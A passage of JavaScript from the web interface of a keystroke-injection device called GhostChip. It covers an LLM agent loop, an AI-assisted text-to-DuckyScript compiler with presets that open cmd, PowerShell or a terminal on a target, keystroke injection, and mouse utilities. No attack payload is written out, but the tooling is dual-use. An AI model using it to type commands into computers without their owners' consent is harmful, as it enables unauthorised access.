    action: '<svg viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2"><path d="M14.7 6.3a1 1 0 0 0 0 1.4l1.6 1.6a1 1 0 0 0 1.4 0l3.77-3.77a6 6 0 0 1-7.94 7.94l-6.91 6.91a2.12 2.12 0 0 1-3-3l6.91-6.91a6 6 0 0 1 7.94-7.94l-3.76 3.76z"/></svg>',
    observation: '<svg viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2"><path d="M4.9 19.1C1.9 16.1 1.9 11.4 4.9 8.4"/><path d="M7.8 16.2c-1.6-1.6-1.6-4.1 0-5.7"/><circle cx="12" cy="12" r="2"/></svg>',
    final: '<svg viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2"><polyline points="20 6 9 17 4 12"/></svg>',
    error: '<svg viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"/><line x1="15" y1="9" x2="9" y2="15"/><line x1="9" y1="9" x2="15" y2="15"/></svg>',
    thinking: '<svg viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"/><polyline points="12 6 12 12 16 14"/></svg>'
  };
  const labels = {
    user: 'You', thought: 'Reasoning', action: 'Tool Call',
    observation: 'Observation', final: 'Done', error: 'Error', thinking: 'Thinking'
  };
  const entry = document.createElement('div');
  entry.className = `agent-entry agent-${type}`;
  const iconDiv = `<div class="agent-entry-icon">${icons[type] || '•'}</div>`;
  let bodyHtml = `<div class="agent-entry-label">${label || labels[type] || type}</div>`;

  if (type === 'thinking') {
    bodyHtml += `<div class="agent-entry-text"><span class="agent-dots"><span></span><span></span><span></span></span>&nbsp;Thinking…</div>`;
  } else if (type === 'action') {
    bodyHtml += `<div class="agent-entry-text"><span class="agent-tool-badge">${label}</span>`;
    if (codeText) bodyHtml += `<code class="agent-code">${escHtml(codeText)}</code>`;
    bodyHtml += `</div>`;
  } else {
    bodyHtml += `<div class="agent-entry-text">${escHtml(text)}</div>`;
  }

  entry.innerHTML = iconDiv + `<div class="agent-entry-body">${bodyHtml}</div>`;
  log.appendChild(entry);
  log.scrollTop = log.scrollHeight;
  return entry;
}



function agentSetStatus(state, text) {
  const dot = $('agentDot');
  const label = $('agentStatusLabel');
  if (dot) { dot.className = 'agent-status-dot' + (state === 'running' ? ' running' : state === 'error' ? ' error' : ''); }
  if (label) label.textContent = text;
}

function agentSetButtons(running) {
  const runBtn = $('agentRunBtn');
  const stopBtn = $('agentStopBtn');
  if (runBtn) runBtn.style.display = running ? 'none' : 'flex';
  if (stopBtn) stopBtn.style.display = running ? 'flex' : 'none';
}

function toggleAgentInspector() {
  agentInspectorOpen = !agentInspectorOpen;
  const body = $('agentToolBody');
  const chev = $('agentInspectorChevron');
  if (body) body.style.display = agentInspectorOpen ? 'block' : 'none';
  if (chev) chev.style.transform = agentInspectorOpen ? 'rotate(180deg)' : '';
}

function updateAgentInspector(toolName, toolInput, toolResult) {
  const inspector = $('agentToolInspector');
  const nameEl = $('agentToolName');
  const body = $('agentToolBody');
  if (inspector) inspector.style.display = 'block';
  if (nameEl) nameEl.textContent = `🔧 ${toolName}`;
  if (body) body.textContent = `INPUT:\n${toolInput}\n\nRESULT:\n${toolResult}`;
}

// ─── Main ReAct Loop ──────────────────────────────────────────
async function runAgent(userMessage) {
  if (agentRunning) return;
  const keyToUse = OPENROUTER_KEY || localStorage.getItem('gc_openrouter_key') || '';
  if (!keyToUse) {
    appendAgentLog('error', 'Error', 'No OpenRouter API key found. Please add your OpenRouter API key in Settings → OpenRouter API Key.');
    return;
  }

  const endpoint = AGENT_ENDPOINT;
  const modelToUse = AGENT_MODEL;

  const headers = {
    'Content-Type': 'application/json',
    'Authorization': 'Bearer ' + keyToUse,
    'HTTP-Referer': window.location.href,
    'X-Title': 'GhostChip AI Agent'
  };

  agentRunning = true;
  agentAbort = false;
  agentSetButtons(true);
  agentSetStatus('running', 'Running agent…');

  // Add user message to log and history
  appendAgentLog('user', 'You', userMessage);
  agentHistory.push({ role: 'user', content: userMessage });

  const MAX_ITER = 10;
  let iteration = 0;

  // Show thinking indicator
  let thinkingEl = appendAgentLog('thinking', 'Thinking', '');

  try {
    while (iteration < MAX_ITER && !agentAbort) {
      iteration++;
      agentSetStatus('running', `Agent thinking… (step ${iteration}/${MAX_ITER})`);

      const messages = [
        { role: 'system', content: AGENT_SYSTEM_PROMPT },
        ...agentHistory
      ];
      let llmRes;
      try {
        const apiRes = await fetch(endpoint, {
          method: 'POST',
          headers,
          body: JSON.stringify({
            model: modelToUse,
            messages,
            temperature: 0.6,
            top_p: 0.95,
            max_tokens: 4096
          })
        });
        if (!apiRes.ok) {
          const err = await apiRes.json().catch(() => ({}));
          throw new Error(err.error?.message || apiRes.statusText);
        }
        const apiData = await apiRes.json();
        llmRes = (apiData.choices[0]?.message?.content || '').trim();
      } catch (e) {
        if (thinkingEl) { thinkingEl.remove(); thinkingEl = null; }
        appendAgentLog('error', 'Groq API Error', e.message);
        agentHistory.push({ role: 'assistant', content: 'Error: ' + e.message });
        break;
      }

      // Remove thinking indicator on first real response
      if (thinkingEl) { thinkingEl.remove(); thinkingEl = null; }

      // Add assistant response to history (assistant role only — no observation yet)
      agentHistory.push({ role: 'assistant', content: llmRes });

      // ── Parse the LLM response ──
      // Thought: everything before Action: or FINAL:
      const thoughtMatch = llmRes.match(/Thought:\s*([\s\S]*?)(?=\nAction:|\nFINAL:|$)/i);
      // Action: single line tool name
      const actionMatch = llmRes.match(/^Action:\s*(.+)$/im);
      // Action Input: everything after "Action Input:" until end-of-string
      // (the model must STOP after this — we enforce it via prompt, not stop tokens)
      const actionInputMatch = llmRes.match(/^Action Input:\s*([\s\S]*)$/im);
      // FINAL: everything after "FINAL:"
      const finalMatch = llmRes.match(/FINAL:\s*([\s\S]*)/i);

      // Show thought
      if (thoughtMatch && thoughtMatch[1].trim()) {
        appendAgentLog('thought', 'Reasoning', thoughtMatch[1].trim());
      }

      // Check for FINAL answer
      if (finalMatch) {
        let finalStr = finalMatch[1].trim().replace(/^Thought:\s*/i, '');
        appendAgentLog('final', 'Done ✓', finalStr);
        speakAgentText(finalStr);
        agentSetStatus('idle', 'Completed ✓');
        break;
      }

      // Check for tool call
      if (!actionMatch) {
        // No action and no FINAL — clean any "Thought:" prefix and show clean response
        let cleanContent = llmRes.replace(/^Thought:\s*/i, '').trim();
        if (thoughtMatch && thoughtMatch[1].trim()) {
          const thoughtText = thoughtMatch[1].trim();
          if (cleanContent === thoughtText || cleanContent.startsWith('Thought:')) {
            cleanContent = ''; // Already displayed in Reasoning bubble above
          }
        }
        if (cleanContent) {
          appendAgentLog('observation', 'Response', cleanContent);
          speakAgentText(cleanContent);
        }
        agentSetStatus('idle', 'Completed ✓');
        break;
      }

      const toolName = actionMatch[1].trim().toLowerCase().replace(/\s+/g, '_').replace(/[^a-z_]/g, '');
      let toolInput = actionInputMatch ? actionInputMatch[1].trim() : '';
      toolInput = toolInput.replace(/\n\s*Observation:[\s\S]*/i, '').trim();

      // Show action in log
      appendAgentLog('action', toolName, '', toolInput);
      agentSetStatus('running', `Calling tool: ${toolName}…`);

      // Execute the tool
      let toolResult = '';
      if (agentTools[toolName]) {
        try {
          toolResult = await agentTools[toolName](toolInput);
        } catch (e) {
          toolResult = 'Tool error: ' + e.message;
        }
      } else {
        toolResult = `Unknown tool: "${toolName}". Available tools: ${Object.keys(agentTools).join(', ')}`;
      }

      // Update inspector
      updateAgentInspector(toolName, toolInput, toolResult);

      // Show observation in UI
      appendAgentLog('observation', 'Observation', toolResult);

      // Inject observation as a user message — this is the standard ReAct pattern.
      // Using role:'user' so the model clearly sees it came from outside (real tool result).
      agentHistory.push({ role: 'user', content: `Observation: ${toolResult}\n\nContinue with the next step using Format A (if more steps needed) or Format B (if done).` });

      // Show next thinking indicator
      thinkingEl = appendAgentLog('thinking', 'Thinking', '');

      // Small delay to prevent rate limiting
      await new Promise(r => setTimeout(r, 300));
    }

    if (iteration >= MAX_ITER && !agentAbort) {
      if (thinkingEl) { thinkingEl.remove(); thinkingEl = null; }
      appendAgentLog('error', 'Limit Reached', `Max iterations (${MAX_ITER}) reached. Agent stopped.`);
      agentSetStatus('idle', `Stopped at max iterations`);
    }

    if (agentAbort) {
      if (thinkingEl) { thinkingEl.remove(); thinkingEl = null; }
      appendAgentLog('error', 'Stopped', 'Agent was stopped by user.');
      agentSetStatus('idle', 'Stopped by user');
    }

  } finally {
    agentRunning = false;
    agentAbort = false;
    agentSetButtons(false);
    if (agentSetStatus && !$('agentStatusLabel')?.textContent.startsWith('Completed')) {
      // only update if not already set to completed
    }
    if (typeof agentVoiceMode !== 'undefined' && agentVoiceMode) {
      setTimeout(() => startSpeechRecognition(), 500);
    }
  }
}

// ─── Agent Voice Mode (Jarvis) ──────────────────────────────────
let agentVoiceMode = false;
let agentRecognition = null;
let agentJarvisVoice = null;

function initVoiceMode() {
  if ('speechSynthesis' in window) {
    window.speechSynthesis.onvoiceschanged = () => {
      const voices = window.speechSynthesis.getVoices();
      agentJarvisVoice = voices.find(v => v.name.includes('Google UK English Male') || v.name.includes('Daniel') || (v.lang === 'en-GB' && v.name.includes('Male'))) || voices.find(v => v.lang.startsWith('en')) || voices[0];
    };
  }
}

function speakAgentText(text) {
  if (!agentVoiceMode || !('speechSynthesis' in window) || !text) return;
  window.speechSynthesis.cancel();
  const clean = text.replace(/[\u2700-\u27BF]|[\uE000-\uF8FF]|\uD83C[\uDC00-\uDFFF]|\uD83D[\uDC00-\uDFFF]|[\u2011-\u26FF]|\uD83E[\uDD10-\uDDFF]/g, ''); // strip emojis
  const utterance = new SpeechSynthesisUtterance(clean);
  if (agentJarvisVoice) utterance.voice = agentJarvisVoice;
  utterance.rate = 1.15;
  utterance.pitch = 1.1;
  window.speechSynthesis.speak(utterance);
}

function toggleVoiceMode() {
  agentVoiceMode = !agentVoiceMode;
  const btn = $('agentVoiceBtn');
  if (agentVoiceMode) {
    btn.style.color = '#00FF41';
    toast('Voice Mode Enabled - Listening...', 'ok');
    startSpeechRecognition();
  } else {
    btn.style.color = 'var(--dim)';
    toast('Voice Mode Disabled', 'warn');
    if (agentRecognition) agentRecognition.stop();
    if ('speechSynthesis' in window) window.speechSynthesis.cancel();
  }
}

function startSpeechRecognition() {
  if (!('webkitSpeechRecognition' in window) && !('SpeechRecognition' in window)) {
    toast('Speech Recognition not supported in this browser.', 'err');
    agentVoiceMode = false;
    $('agentVoiceBtn').style.color = 'var(--dim)';
    return;
  }
  const SpeechRec = window.SpeechRecognition || window.webkitSpeechRecognition;
  if (!agentRecognition) {
    agentRecognition = new SpeechRec();
    agentRecognition.continuous = true;
    agentRecognition.interimResults = false;
    agentRecognition.lang = 'en-US';

    agentRecognition.onresult = (event) => {
      if (!agentVoiceMode) return;
      const transcript = event.results[event.results.length - 1][0].transcript.trim();
      if (transcript && !agentRunning) {
        $('agentInput').value = transcript;
        runAgentFromInput();
      }
    };

    agentRecognition.onerror = (event) => { console.log('Speech error:', event.error); };

    agentRecognition.onend = () => {
      if (agentVoiceMode && !agentRunning) {
        try { agentRecognition.start(); } catch(e){}
      }
    };
  }
  
  if (!agentRunning) {
    try { agentRecognition.start(); } catch(e){}
  }
}

// ─── Lifecycle Functions ──────────────────────────────────────
function initAiAgent() {
  agentAbort = false;
  agentSetStatus('idle', 'Idle — ready for instructions');
  agentSetButtons(false);
  initVoiceMode();
  // Focus input
  setTimeout(() => { const ta = $('agentInput'); if (ta) ta.focus(); }, 200);
}

function stopAgent() {
  agentAbort = true;
}

function clearAgentLog() {
  agentHistory = [];
  const log = $('agentLog');
  if (!log) return;
  log.innerHTML = `
    <div class="agent-entry agent-welcome">
      <div class="agent-entry-icon">🤖</div>
      <div class="agent-entry-body">
        <div class="agent-entry-label">GhostChip AI Agent</div>
        <div class="agent-entry-text">Log cleared. Ready for new instructions.</div>
      </div>
    </div>`;
  const inspector = $('agentToolInspector');
  if (inspector) inspector.style.display = 'none';
  agentSetStatus('idle', 'Idle — ready for instructions');
}

function runAgentFromInput() {
  const ta = $('agentInput');
  if (!ta) return;
  const msg = ta.value.trim();
  if (!msg) { ta.focus(); return; }
  ta.value = '';
  runAgent(msg);
}

function agentInputKeydown(e) {
  if (e.key === 'Enter' && !e.shiftKey) {
    e.preventDefault();
    runAgentFromInput();
  }
}

function agentQuickPrompt(text) {
  const ta = $('agentInput');
  if (ta) { ta.value = text; ta.focus(); }
}

// ═══════════════════════════════════════════════════════════════
//  CODE TYPER — Plain Code & Text-to-HID Compiler Studio
// ═══════════════════════════════════════════════════════════════

let ctActiveHeader = 'none';
let ctSavedSnippets = {};

function initCodeTyper() {
  updateCodeTyperCompiled();

  // Initialize Line Wrap preference (defaults to true for optimal mobile/desktop viewing)
  const savedWrap = localStorage.getItem('gc_ct_wrap');
  const isWrap = savedWrap === null ? true : savedWrap === '1';
  const wrapToggle = $('ctWrapToggle');
  if (wrapToggle) wrapToggle.checked = isWrap;
  const inputTa = $('codeTyperInput');
  const scrollBtns = $('ctScrollBtns');
  if (inputTa) {
    if (isWrap) {
      inputTa.classList.remove('no-wrap');
      if (scrollBtns) scrollBtns.style.display = 'none';
    } else {
      inputTa.classList.add('no-wrap');
      if (scrollBtns) scrollBtns.style.display = 'inline-flex';
    }
  }

  // Enable Tab key indentation inside textarea
  const ta = $('codeTyperInput');
  if (ta && !ta._tabBound) {
    ta._tabBound = true;
    ta.addEventListener('keydown', function(e) {
      if (e.key === 'Tab') {
        e.preventDefault();
        const start = this.selectionStart;
        const end = this.selectionEnd;
        this.value = this.value.substring(0, start) + '    ' + this.value.substring(end);
        this.selectionStart = this.selectionEnd = start + 4;
        updateCodeTyperCompiled();
      }
    });
  }
  // Sync line numbers on scroll too
  if (ta) ta.addEventListener('scroll', ctSyncLineNums);
  ctSyncLineNums();
}

function ctToggleWrap() {
  const ta = $('codeTyperInput');
  const toggle = $('ctWrapToggle');
  const scrollBtns = $('ctScrollBtns');
  if (!ta) return;
  const isWrapped = toggle ? toggle.checked : true;
  if (isWrapped) {
    ta.classList.remove('no-wrap');
    if (scrollBtns) scrollBtns.style.display = 'none';
  } else {
    ta.classList.add('no-wrap');
    if (scrollBtns) scrollBtns.style.display = 'inline-flex';
  }
  localStorage.setItem('gc_ct_wrap', isWrapped ? '1' : '0');
  ctSyncLineNums();
}

function ctScrollEditor(dir) {
  const ta = $('codeTyperInput');
  if (!ta) return;
  if (dir === 'right') {
    ta.scrollBy({ left: 220, behavior: 'smooth' });
  } else if (dir === 'left') {
    ta.scrollBy({ left: -220, behavior: 'smooth' });
  }
}

function ctSyncLineNums() {
  const ta = $('codeTyperInput');
  const gutter = $('ctLineNums');
  if (!ta || !gutter) return;
  const lines = ta.value.split('\n').length;
  let nums = '';
  for (let i = 1; i <= Math.max(lines, 1); i++) nums += i + '\n';
  // Only rebuild DOM text when line count actually changes
  if (gutter.textContent !== nums) gutter.textContent = nums;
  // Sync scroll position (gutter has overflow-y:hidden scrollbar but is scrollable via JS)
  gutter.scrollTop = ta.scrollTop;
}

function ctInsertHeader(preset) {
  ctActiveHeader = preset;
  updateCodeTyperCompiled();
}

function compileTextToDucky(rawText, delayMs = 300, autoEnter = true, headerPreset = 'none') {
  if (!rawText) return '';
  const lines = rawText.split(/\r?\n/);
  const compiledLines = [];

  // Target Opener Headers
  if (headerPreset === 'win_cmd') {
    compiledLines.push('REM --- Target: Windows CMD ---');
    compiledLines.push('GUI r');
    compiledLines.push('DELAY 1000');
    compiledLines.push('STRING cmd');
    compiledLines.push('ENTER');
    compiledLines.push('DELAY 1500');
  } else if (headerPreset === 'win_powershell') {
    compiledLines.push('REM --- Target: Windows PowerShell ---');
    compiledLines.push('GUI r');
    compiledLines.push('DELAY 1000');
    compiledLines.push('STRING powershell');
    compiledLines.push('ENTER');
    compiledLines.push('DELAY 2000');
  } else if (headerPreset === 'mac_terminal') {
    compiledLines.push('REM --- Target: macOS Terminal ---');
    compiledLines.push('GUI SPACE');
    compiledLines.push('DELAY 1000');
    compiledLines.push('STRING terminal');
    compiledLines.push('ENTER');
    compiledLines.push('DELAY 1500');
  } else if (headerPreset === 'linux_terminal') {
    compiledLines.push('REM --- Target: Linux Terminal ---');
    compiledLines.push('CTRL ALT t');
    compiledLines.push('DELAY 1500');
  }

  // Add a small initial delay so the HID device doesn't drop the very
  // first STRING before the target input field has focus.
  // (Only needed when no preset header already provides an initial delay.)
  const hasHeader = headerPreset !== 'none';
  if (!hasHeader && lines.some(l => l.length > 0)) {
    compiledLines.push('DELAY 200');
  }

  for (let i = 0; i < lines.length; i++) {
    const line = lines[i];
    if (line.length === 0) {
      if (autoEnter) compiledLines.push('ENTER');
    } else {
      compiledLines.push('STRING ' + line);
      if (autoEnter) compiledLines.push('ENTER');
    }
    if (delayMs > 0) {
      compiledLines.push('DELAY ' + delayMs);
    }
  }

  return compiledLines.join('\n');
}

function updateCodeTyperCompiled() {
  const inputEl = $('codeTyperInput');
  const outputEl = $('codeTyperCompiled');
  const delaySel = $('ctDelaySelect');
  const autoEnterEl = $('ctAutoEnter');
  if (!inputEl || !outputEl) return;

  const raw = inputEl.value;
  const delayMs = delaySel ? parseInt(delaySel.value, 10) || 0 : 300;
  const autoEnter = autoEnterEl ? autoEnterEl.checked : true;

  const compiled = compileTextToDucky(raw, delayMs, autoEnter, ctActiveHeader);
  outputEl.value = compiled;

  // Stats
  const rawLines = raw ? raw.split('\n').length : 0;
  const compiledLines = compiled ? compiled.split('\n').length : 0;

  const rawStats = $('ctRawStats');
  const compiledStats = $('ctCompiledStats');
  if (rawStats) rawStats.textContent = `${rawLines} line${rawLines === 1 ? '' : 's'}`;
  if (compiledStats) compiledStats.textContent = `${compiledLines} command line${compiledLines === 1 ? '' : 's'}`;
}

async function ctTypeHid() {
  const compiled = $('codeTyperCompiled')?.value?.trim();
  if (!compiled) { toast('Enter code or text first', 'warn'); return; }
  toast('Sending keystrokes to target…', 'warn', 3000);
  try {
    await deviceFetch('/', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'duckyscript=' + encodeURIComponent(compiled)
    });
    toast('Keystrokes injected successfully ✓');
  } catch (e) {
    toast('Error sending keystrokes: ' + e.message, 'err');
  }
}

function ctToEditor() {
  const compiled = $('codeTyperCompiled')?.value?.trim();
  if (!compiled) { toast('Enter code or text first', 'warn'); return; }
  // Navigate to the scripts page (where the DuckyScript editor lives)
  const scriptsNav = document.querySelectorAll('.nav-item')[0];
  goPage('scripts', scriptsNav);
  // Small delay for the page transition, then populate the editor
  setTimeout(() => {
    const ta = $('editor');
    if (ta) {
      ta.value = compiled;
      ta.dispatchEvent(new Event('input'));
      if (typeof liveCompile === 'function') liveCompile();
      if (typeof renderEditor === 'function') renderEditor();
      toast('Pushed to DuckyScript Editor ✓');
    } else {
      toast('Editor not found', 'err');
    }
  }, 320);
}

async function ctSaveSd() {
  const compiled = $('codeTyperCompiled')?.value?.trim();
  if (!compiled) { toast('Enter code or text first', 'warn'); return; }

  const filename = prompt('Filename to save on SD card:', 'code_snippet.txt');
  if (!filename) return;

  // Sanitise and ensure .txt extension
  let safeName = filename.trim().replace(/^\/+/, '').replace(/\//g, '_');
  if (!safeName) safeName = 'code_snippet.txt';
  if (!safeName.match(/\.[a-zA-Z0-9]+$/)) safeName += '.txt';

  const folder   = '/CodeSnippets';
  const fullPath = folder + '/' + safeName;

  toast('Saving to SD card...', 'warn', 4000);

  try {
    // Step 1: ensure /CodeSnippets folder exists (mkdir is idempotent on GhostChip)
    try {
      await fmFetchPost('/fm/mkdir?path=' + encodeURIComponent(folder));
    } catch (_) { /* already exists - ok */ }

    // Step 2: upload file content as multipart FormData (same as Favourites / Vault)
    const uploadUrl   = fmBase() + '/fm/upload?path=' + encodeURIComponent(folder);
    const crossOrigin = new URL(uploadUrl).origin !== location.origin;
    const blob = new Blob([compiled], { type: 'text/plain' });
    const file = new File([blob], safeName, { type: 'text/plain' });
    const fd   = new FormData();
    fd.append('file', file, safeName);

    const opts = crossOrigin
      ? { method: 'POST', mode: 'no-cors', body: fd }
      : { method: 'POST', headers: { 'Accept': '*/*' }, body: fd };

    await fetch(uploadUrl, opts);
    toast('Saved to SD: ' + fullPath + ' ✓');
  } catch (e) {
    toast('Error saving to SD card: ' + (e.message || e), 'err');
  }
}

function ctCopyCompiled() {
  const compiled = $('codeTyperCompiled')?.value?.trim();
  if (!compiled) { toast('Enter code or text first', 'warn'); return; }
  navigator.clipboard.writeText(compiled).then(() => {
    toast('DuckyScript copied to clipboard ✓');
  }).catch(() => {
    toast('Failed to copy to clipboard', 'err');
  });
}

function ctClear() {
  const ta = $('codeTyperInput');
  if (ta) {
    ta.value = '';
    updateCodeTyperCompiled();
    ctSyncLineNums();
    ta.focus();
    toast('Editor cleared');
  }
}

// ─── Code Typer OpenRouter AI Assistant ───
function ctToggleAiBar() {
  const bar = $('ctAiBar');
  const btn = $('ctAiToggleBtn');
  if (!bar) return;
  const isHidden = bar.style.display === 'none' || !bar.style.display;
  bar.style.display = isHidden ? 'flex' : 'none';
  if (btn) btn.classList.toggle('active', isHidden);

  if (isHidden) {
    // Check if OpenRouter key exists
    const key = OPENROUTER_KEY || localStorage.getItem('gc_openrouter_key') || '';
    const keyNotice = $('ctAiKeyNotice');
    if (keyNotice) keyNotice.style.display = key ? 'none' : 'block';

    const input = $('ctAiPromptInput');
    if (input) {
      input.focus();
      if (!input._boundKeydown) {
        input._boundKeydown = true;
        input.addEventListener('keydown', (e) => {
          if (e.key === 'Enter' && (e.ctrlKey || e.metaKey)) {
            e.preventDefault();
            ctGenerateAI();
          }
        });
      }
    }
  }
}

function ctAiSetPrompt(prefix) {
  const bar = $('ctAiBar');
  const btn = $('ctAiToggleBtn');
  if (bar && bar.style.display === 'none') {
    bar.style.display = 'flex';
    if (btn) btn.classList.add('active');
  }
  const input = $('ctAiPromptInput');
  if (input) {
    input.value = prefix;
    input.focus();
    input.selectionStart = input.selectionEnd = input.value.length;
  }
}

function ctSaveInlineKey() {
  const input = $('ctAiInlineKeyInput');
  const k = input?.value?.trim();
  if (!k) { toast('Enter OpenRouter API key first', 'warn'); return; }
  OPENROUTER_KEY = k;
  localStorage.setItem('gc_openrouter_key', k);
  try {
    deviceFetch('/saveOpenRouterKey', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'apiKey=' + encodeURIComponent(k)
    });
  } catch (e) {}
  if ($('openrouterApiKeyInput')) $('openrouterApiKeyInput').value = '';
  const keyNotice = $('ctAiKeyNotice');
  if (keyNotice) keyNotice.style.display = 'none';
  toast('OpenRouter API Key saved ✓');
}

async function ctGenerateAI() {
  const promptInput = $('ctAiPromptInput')?.value?.trim();
  if (!promptInput) {
    toast('Please enter a description or prompt for the AI', 'warn');
    $('ctAiPromptInput')?.focus();
    return;
  }

  const keyToUse = OPENROUTER_KEY || localStorage.getItem('gc_openrouter_key') || '';
  if (!keyToUse || keyToUse.length < 5) {
    const keyNotice = $('ctAiKeyNotice');
    if (keyNotice) keyNotice.style.display = 'block';
    toast('Please enter your OpenRouter API Key first', 'err');
    $('ctAiInlineKeyInput')?.focus();
    return;
  }

  const modelSelect = $('ctAiModelSelect');
  const modelToUse = modelSelect ? modelSelect.value : 'google/gemini-2.0-flash-001';

  const btn = $('ctAiGenBtn');
  const oldBtnHtml = btn ? btn.innerHTML : '';
  if (btn) {
    btn.disabled = true;
    btn.innerHTML = '<span>Generating…</span>';
  }

  toast(`Generating content with ${modelToUse.split('/')[1] || 'AI'}…`, 'warn', 6000);

  const endpoint = 'https://openrouter.ai/api/v1/chat/completions';
  const headers = {
    'Content-Type': 'application/json',
    'Authorization': 'Bearer ' + keyToUse,
    'HTTP-Referer': window.location.href,
    'X-Title': 'GhostChip Code Typer'
  };

  const systemInstruction = `You are an expert typing assistant for GhostChip Code Typer.
The user wants you to create ANY content (programming code, shell script, payload, configuration, documentation, professional/casual email, resignation letter, note, memo, poem, or raw text).

STRICT RULES:
1. Output ONLY the raw content itself.
2. DO NOT include conversational text, preambles, explanations, or greeting intros (e.g. "Sure, here is the code:").
3. DO NOT wrap the output in markdown code fences (no \`\`\` or \`\`\`language tags) - output pure plain text so it can be typed directly via USB HID keystroke simulation.
4. Maintain exact spacing, indentation, and structure appropriate for the requested content.`;

  try {
    const res = await fetch(endpoint, {
      method: 'POST',
      headers,
      body: JSON.stringify({
        model: modelToUse,
        messages: [
          { role: 'system', content: systemInstruction },
          { role: 'user', content: promptInput }
        ],
        temperature: 0.5,
        max_tokens: 4000
      })
    });

    if (!res.ok) {
      let errMsg = res.statusText;
      try {
        const errJson = await res.json();
        errMsg = errJson.error?.message || errMsg;
      } catch (_) {}
      throw new Error(errMsg);
    }

    const data = await res.json();
    let content = data.choices?.[0]?.message?.content;
    if (!content) throw new Error('No content returned from OpenRouter AI');

    // Strip accidental markdown code blocks if the model still wrapped it
    content = content.replace(/^```[a-zA-Z0-9_-]*\r?\n/, '').replace(/\r?\n```\s*$/, '');

    // Set into editor
    const ta = $('codeTyperInput');
    if (ta) {
      ta.value = content;
      updateCodeTyperCompiled();
      ctSyncLineNums();
      ta.focus();
    }

    toast('✨ Content generated & loaded into Code Typer ✓');
  } catch (e) {
    toast('OpenRouter Error: ' + (e.message || e), 'err', 5000);
  } finally {
    if (btn) {
      btn.disabled = false;
      btn.innerHTML = oldBtnHtml;
    }
  }
}

// ─── Media Controller App ───
function sendMediaCmd(cmd) {
  navigator.vibrate && navigator.vibrate(15);
  deviceFetch('/media', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: `cmd=${encodeURIComponent(cmd)}`
  });
}

// ─── Mouse Utility App ───
let muClickerInterval = null;
let muJigglerInterval = null;
let muClickCount = 0;
let muJiggleState = 1;

function initMouseUtilApp() {
  muShowView('menu');
}

function muShowView(view) {
  $('mu-menu').style.display = (view === 'menu') ? 'flex' : 'none';
  $('mu-clicker').style.display = (view === 'clicker') ? 'flex' : 'none';
  $('mu-jiggler').style.display = (view === 'jiggler') ? 'flex' : 'none';
  $('mu-drawpad').style.display = (view === 'drawpad') ? 'flex' : 'none';
  $('mu-drunk').style.display = (view === 'drunk') ? 'flex' : 'none';
  $('mu-scroller').style.display = (view === 'scroller') ? 'flex' : 'none';
  $('mu-presenter').style.display = (view === 'presenter') ? 'flex' : 'none';
  if (view === 'drawpad') initDrawPadApp();
  if (view === 'menu') muCleanup(); // Stop everything if returning to menu
}

function muCleanup() {
  muStopClicker();
  muStopJiggler();
  muStopDrunk();
  muStopScroll();
  if (muDrawHeld) {
    deviceFetch('/mouse', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: `release=left` });
    muDrawHeld = false;
  }
}

// Auto Clicker
function muStartClicker() {
  if (muClickerInterval) return;
  const target = parseInt($('mu-clicks-target').value) || 0;
  muClickCount = 0;
  
  $('mu-clicker-start').disabled = true;
  $('mu-clicker-stop').disabled = false;
  
  const delayMs = parseInt($('mu-clicks-delay').value) || 100;
  
  muClickerInterval = setInterval(() => {
    deviceFetch('/mouse', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'click=left'
    }).catch(e => console.error("Click error:", e));
    
    muClickCount++;
    $('mu-clicks-counter').innerText = `${muClickCount} / ${target || '∞'}`;
    
    if (target > 0 && muClickCount >= target) {
      muStopClicker();
    }
  }, Math.max(10, delayMs)); // minimum 10ms
}

function muStopClicker() {
  if (muClickerInterval) {
    clearInterval(muClickerInterval);
    muClickerInterval = null;
  }
  const target = parseInt($('mu-clicks-target').value) || 0;
  $('mu-clicks-counter').innerText = `${muClickCount} / ${target || '∞'}`;
  $('mu-clicker-start').disabled = false;
  $('mu-clicker-stop').disabled = true;
}

// Mouse Jiggler
function muStartJiggler() {
  if (muJigglerInterval) return;
  const speed = parseInt($('mu-jiggle-speed').value) || 2000;
  
  $('mu-jiggler-start').disabled = true;
  $('mu-jiggler-stop').disabled = false;
  $('mu-jiggle-icon').style.opacity = '1';
  $('mu-jiggle-icon').style.color = 'var(--primary)';
  
  muJigglerInterval = setInterval(() => {
    let delta = (muJiggleState === 1) ? 10 : -10; // 10 pixels to ensure OS registers movement
    muJiggleState *= -1;
    $('mu-jiggle-icon').style.transform = (muJiggleState === 1) ? 'rotate(10deg)' : 'rotate(-10deg)';
    
    deviceFetch('/mouse', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: `x=${delta}&y=0`
    }).catch(e => console.error("Jiggle error:", e));
  }, speed);
}

function muStopJiggler() {
  if (muJigglerInterval) {
    clearInterval(muJigglerInterval);
    muJigglerInterval = null;
  }
  $('mu-jiggler-start').disabled = false;
  $('mu-jiggler-stop').disabled = true;
  $('mu-jiggle-icon').style.opacity = '0.3';
  $('mu-jiggle-icon').style.color = '';
  $('mu-jiggle-icon').style.transform = 'rotate(0deg)';
}

// ─── Draw Pad ───
let muDrawMode = 'mouse';
let muDrawHeld = false;

function muSetDrawMode(mode) {
  muDrawMode = mode;
  $('mu-dp-mouse-btn').className = mode === 'mouse' ? 'btn btn-primary' : 'btn btn-outline';
  $('mu-dp-draw-btn').className = mode === 'draw' ? 'btn btn-primary' : 'btn btn-outline';
  if (muDrawHeld) {
    deviceFetch('/mouse', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: `release=left` });
    muDrawHeld = false;
  }
}

function initDrawPadApp() {
  document.querySelectorAll('.trackpad-draw').forEach(pad => {
    if (pad.hasAttribute('data-draw-init')) return;
    pad.setAttribute('data-draw-init', '1');

